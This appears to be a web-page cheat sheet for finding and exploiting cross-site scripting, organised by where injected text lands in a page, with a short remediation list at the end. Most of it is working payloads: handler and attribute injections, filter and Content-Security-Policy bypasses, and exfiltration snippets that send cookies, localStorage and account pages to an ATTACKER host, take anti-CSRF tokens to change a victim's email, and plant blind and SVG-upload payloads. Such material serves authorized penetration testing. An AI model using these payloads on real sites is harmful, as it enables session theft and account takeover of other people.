---
title: Cross-site scripting — Reference
brand: X<span>SS</span>
tagline: XSS reference · by context
sub: Find where your text lands, then use the payload for that place
---
A practical reference for finding and exploiting **cross-site scripting**. It is organised by the
question that decides everything: where, exactly, does your text end up in the page? Use only on
systems you are authorized to test. `ATTACKER` stands for a server you control.

# Workflow

```
1. Send a marker nobody else would type:        zqx7"'<>
2. Find it in the response (view source, not the rendered page) and in the DOM (inspector).
3. Note what came back changed:  <  >  "  '  \  encoded, removed or escaped?
4. Name the context (next table) and pick the smallest payload that leaves it.
5. Prove impact: read something that belongs to another user, do not stop at an alert.
```

> A payload that works in your browser proves that the page is vulnerable. The finding is what
> it can do in somebody else's: steal a session, read their pages, act as them.

# Where does my text land? {#contexts}

| I see my marker... | Context | Section |
|---|---|---|
| between tags: `<p>zqx7</p>` | HTML | [HTML, between tags](#html-between-tags) |
| in a quoted attribute: `value="zqx7"` | Attribute | [Inside an attribute](#inside-an-attribute) |
| in a `<script>` block: `var q = 'zqx7'` | JavaScript string | [Inside a script](#inside-a-script) |
| in `href`, `src`, `action` | URL | [Links and URLs](#links-and-urls) |
| nowhere in the response, but on the page | DOM | [DOM](#dom) |
| on a page I cannot see | Blind | [Blind](#blind) |

# Payloads by context

## HTML, between tags {#html-between-tags}

Nothing to break out of. If `<` survives, any element does.

```
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<body onpageshow=alert(document.domain)>
```

Inside `<title>`, `<textarea>`, `<style>`, `<noscript>` or an HTML comment the text is not parsed
as markup. Close the element first:

```
</title><script>alert(1)</script>
</textarea><img src=x onerror=alert(1)>
--><img src=x onerror=alert(1)>
```

## Inside an attribute {#inside-an-attribute}

Test the quote that delimits the value. If it survives, you can add attributes even when `<` and
`>` are encoded.

```
# The quote and the brackets survive: leave the tag
"><img src=x onerror=alert(1)>

# Only the quote survives: stay in the tag, add a handler that fires by itself
" autofocus onfocus=alert(1) x="
" onfocus=alert(1) autofocus tabindex=1 x="
' autofocus onfocus=alert(1) x='

# Handlers that need the user (lower impact, still a finding)
" onmouseover=alert(1) x="
" accesskey=x onclick=alert(1) x="

# No quotes around the value: a space is enough
x onfocus=alert(1) autofocus
```

> Inside an attribute the browser decodes HTML entities before using the value. In an event
> handler or a `javascript:` URL, `&#39;` is a quote again.

## Inside a script {#inside-a-script}

Look at what the page does to `'`, `"`, `\`, `<` and newlines.

```
# Nothing is escaped: close the string, run code, comment the rest
';alert(1)//
'-alert(1)-'
"-alert(1)-"

# The quote is escaped (\') but the backslash is not: your backslash eats theirs
\';alert(1)//

# Quotes are escaped properly but < is not: leave the whole script block
</script><img src=x onerror=alert(1)>

# Inside a template literal (backticks): no quote needed
${alert(1)}

# Your own code may not contain quotes
alert(String.fromCharCode(88,83,83))      alert(/XSS/.source)      alert`1`
fetch(`//ATTACKER/c?${document.cookie}`)
```

> The HTML parser finds `</script>` before the JavaScript parser sees anything, so that sequence
> ends the block even inside a string.

## Links and URLs {#links-and-urls}

A URL you control is code if the scheme is `javascript:`. It runs when the link is followed.

```
javascript:alert(document.domain)
# Filters that look for "http://" somewhere, or for a valid-looking host
javascript:alert(1)//http://example.com
javascript://example.com/%0aalert(1)
# Filters that look for the word
JaVaScRiPt:alert(1)          java&#x09;script:alert(1)         &#106;avascript:alert(1)
# Other places that take a URL
<iframe src="javascript:alert(1)">     <form action="javascript:alert(1)"><button>go
<a href="data:text/html,<script>alert(1)</script>">     (runs in a blank origin: no cookies)
```

## DOM: the page does it to itself {#dom}

The server never sees the payload, or sees it and returns it harmlessly. A script on the page
reads it from a **source** and writes it into a **sink**. Read the scripts.

| Sources (you control) | Sinks (dangerous) |
|---|---|
| `location.hash`, `location.search`, `location.href` | `innerHTML`, `outerHTML`, `insertAdjacentHTML` |
| `document.referrer`, `window.name` | `document.write`, `document.writeln` |
| `postMessage` data | `eval`, `setTimeout("...")`, `new Function` |
| `localStorage`, cookies | `location = ...`, `a.href = ...`, `iframe.src = ...` |
| | jQuery: `$(...)`, `.html()`, `.append()` |

```
# innerHTML does not run <script>, everything else works
#<img src=x onerror=alert(1)>
#city=<svg onload=alert(1)>

# document.write does run <script>
?q=<script>alert(1)</script>

# The sink is a URL
#javascript:alert(1)

# The sink is eval / setTimeout with a string
#1;alert(1)
```

```
# Find sinks fast in the page's scripts
grep -nE "innerHTML|outerHTML|document\.write|insertAdjacentHTML|eval\(|setTimeout\(|location\s*=" *.js
```

## postMessage {#postmessage}

A page that listens for messages must check who sent them. Look for the listener and for the
missing `event.origin` test.

```
window.addEventListener('message', e => { box.innerHTML = e.data.html })     // no origin check
```

Any other window can send that message: a frame you host, or a window you open.

```
<!-- hosted on ATTACKER -->
<script>
onclick = () => {                                   // window.open needs a click
  const w = open('https://TARGET/page-with-listener');
  setTimeout(() => w.postMessage({html: '<img src=x onerror=alert(document.domain)>'}, '*'), 1500);
};
</script>

<!-- or in a frame, when the target can be framed and does not need its cookies -->
<iframe src="https://TARGET/page" onload="this.contentWindow.postMessage({html:'<img src=x onerror=alert(1)>'},'*')">
```

> In a frame on another site the target usually loads without its cookies (SameSite). A window
> opened with `window.open` is a top-level page and keeps them.

## Stored {#stored}

Same contexts, different delivery: the payload is saved and runs for everyone who opens the page.
No link to send. List every place that shows text written by users:

```
comments, reviews, messages         profile fields (name, bio, website, avatar)
file names, upload metadata         support tickets, contact forms, order notes
headers that end up in a log panel: User-Agent, Referer, X-Forwarded-For
```

## Uploads {#uploads}

A file served from the application's own origin with an active type is a page of that origin.

```
<!-- x.svg: an image when embedded with <img>, a document when opened directly -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://ATTACKER/c?' + document.cookie)</script>
</svg>
```

Also worth trying: `.html`, `.htm`, `.xml`, `.xhtml`, a file with no extension (the browser sniffs
it) and a correct image with the payload in a field that the page later prints (EXIF, file name).

# Getting past defences

## Filters {#filters}

Find out what the filter removes, then what it forgot. One probe per idea.

```
# It removes <script>: use a handler
<img src=x onerror=alert(1)>
# It removes handlers after a space: other separators are legal
<svg/onload=alert(1)>          <img src="x"onerror=alert(1)>         <img/src="x"/onerror=alert(1)>
# It matches case, or matches once
<ScRiPt>alert(1)</sCrIpT>      <scr<script>ipt>alert(1)</scr</script>ipt>
# It knows the common handlers
onpointerenter  onanimationstart  ontoggle  onbeforetoggle  onfocusin  onauxclick  oncontentvisibilityautostatechange
# It blocks words inside your code
window['al'+'ert'](1)          top[/al/.source+/ert/.source](1)      eval(atob('YWxlcnQoMSk='))
# It blocks parentheses
alert`1`                       onerror=alert;throw 1                  location='javascript:alert\x281\x29'
# It blocks spaces
<svg/onload=alert(1)>          <img%09src=x%0conerror=alert(1)>
```

## Content-Security-Policy {#csp}

Read the header before anything else. Each directive is a list of what is allowed, and whatever
it forgets is open.

| The policy says | What still works |
|---|---|
| `script-src 'self'` | A file on the site whose content you control: an upload, or a **JSONP** endpoint: `<script src="/api?callback=alert(1)//">` |
| `script-src 'unsafe-inline'` | Everything. It only looks like a policy. |
| `script-src https://cdn.example` | Any script on that host: old libraries with gadgets, JSONP, uploaded files |
| `script-src 'nonce-...'` with no `base-uri` | `<base href="https://ATTACKER/">`: scripts with a relative `src` are now loaded from your server, and they carry the nonce |
| a nonce that is the same on every response | Reuse it: `<script nonce="THE-NONCE">` |
| `default-src 'self'` and no `form-action` | Send data out with a form: `<form action=https://ATTACKER>` |
| no `frame-ancestors` | The page can be framed (clickjacking, postMessage) |

```
# default-src / connect-src block fetch and images to your server? Navigation is not covered.
location = 'https://ATTACKER/c?' + encodeURIComponent(data)
# ...or leave the data inside the application, where you can read it later
fetch('/comments', {method: 'POST', body: new URLSearchParams({text: data})})
```

> After a `<base>` tag, relative URLs in your own script change as well. Use absolute URLs for
> the target once you have moved the base.

## HttpOnly

`document.cookie` does not show HttpOnly cookies, so the session cannot be copied. It does not
have to be: your script already runs in the victim's browser and every request it makes carries
that cookie. See [Use the session where it is](#ride-the-session).

# From alert to impact

## Steal the session {#steal-the-session}

```
fetch('https://ATTACKER/c?' + encodeURIComponent(document.cookie))
new Image().src = 'https://ATTACKER/c?' + encodeURIComponent(document.cookie)
navigator.sendBeacon('https://ATTACKER/c', document.cookie)
location = 'https://ATTACKER/c?' + encodeURIComponent(document.cookie)      // loud: the victim leaves the page
```

Then put the cookie in your own browser (developer tools, Application, Cookies) and open the site.
Also worth taking: `localStorage` and `sessionStorage` (tokens of single-page apps).

```
fetch('https://ATTACKER/c', {method: 'POST', body: JSON.stringify(localStorage)})
```

## Use the session where it is {#ride-the-session}

```
// read a page as the victim and send it out
fetch('/account').then(r => r.text()).then(t => fetch('https://ATTACKER/c', {method: 'POST', body: t}))

// act as the victim: take the anti-CSRF token from the form, then post it
fetch('/account/email').then(r => r.text()).then(t => {
  const token = t.match(/name="csrf" value="([^"]+)"/)[1];
  return fetch('/account/email', {method: 'POST', body: new URLSearchParams({csrf: token, email: 'me@attacker.example'})});
})
```

## Blind: somebody else sees it {#blind}

The payload lands on a page you cannot open: a support inbox, an admin panel, a log viewer. Use a
payload that calls home and tells you where it ran.

```
<script src=https://ATTACKER/x.js></script>
"><img src=x onerror="fetch('https://ATTACKER/c',{method:'POST',body:location+'\n'+document.cookie+'\n'+document.body.innerHTML})">
```

Work in two steps: first ask for the address and the content of the page, read the menu, then
make the victim's browser fetch the pages that matter. Put the payload in every field that a
person might read later, each with a different marker, to learn which one fired.

# Remediation

- Encode on output, for the context: HTML entities between tags and in quoted attributes,
  JavaScript string escaping (or `JSON.stringify`) inside scripts. Template engines that encode
  by default do most of this.
- Never build HTML from strings in the browser: `textContent` and `setAttribute` instead of
  `innerHTML`. If users must write HTML, sanitise it with a maintained library (DOMPurify).
- Accept only `http:` and `https:` in user-supplied links, checked at the start of the URL.
- Check `event.origin` in every `message` listener.
- Serve uploads from another origin, with `Content-Disposition: attachment` and
  `X-Content-Type-Options: nosniff`.
- Cookies: `HttpOnly`, `Secure`, `SameSite`. It limits the damage, it does not remove the bug.
- Content-Security-Policy with nonces or hashes, plus `base-uri 'none'`, `object-src 'none'` and
  `form-action 'self'`. A second line of defence, not the first.
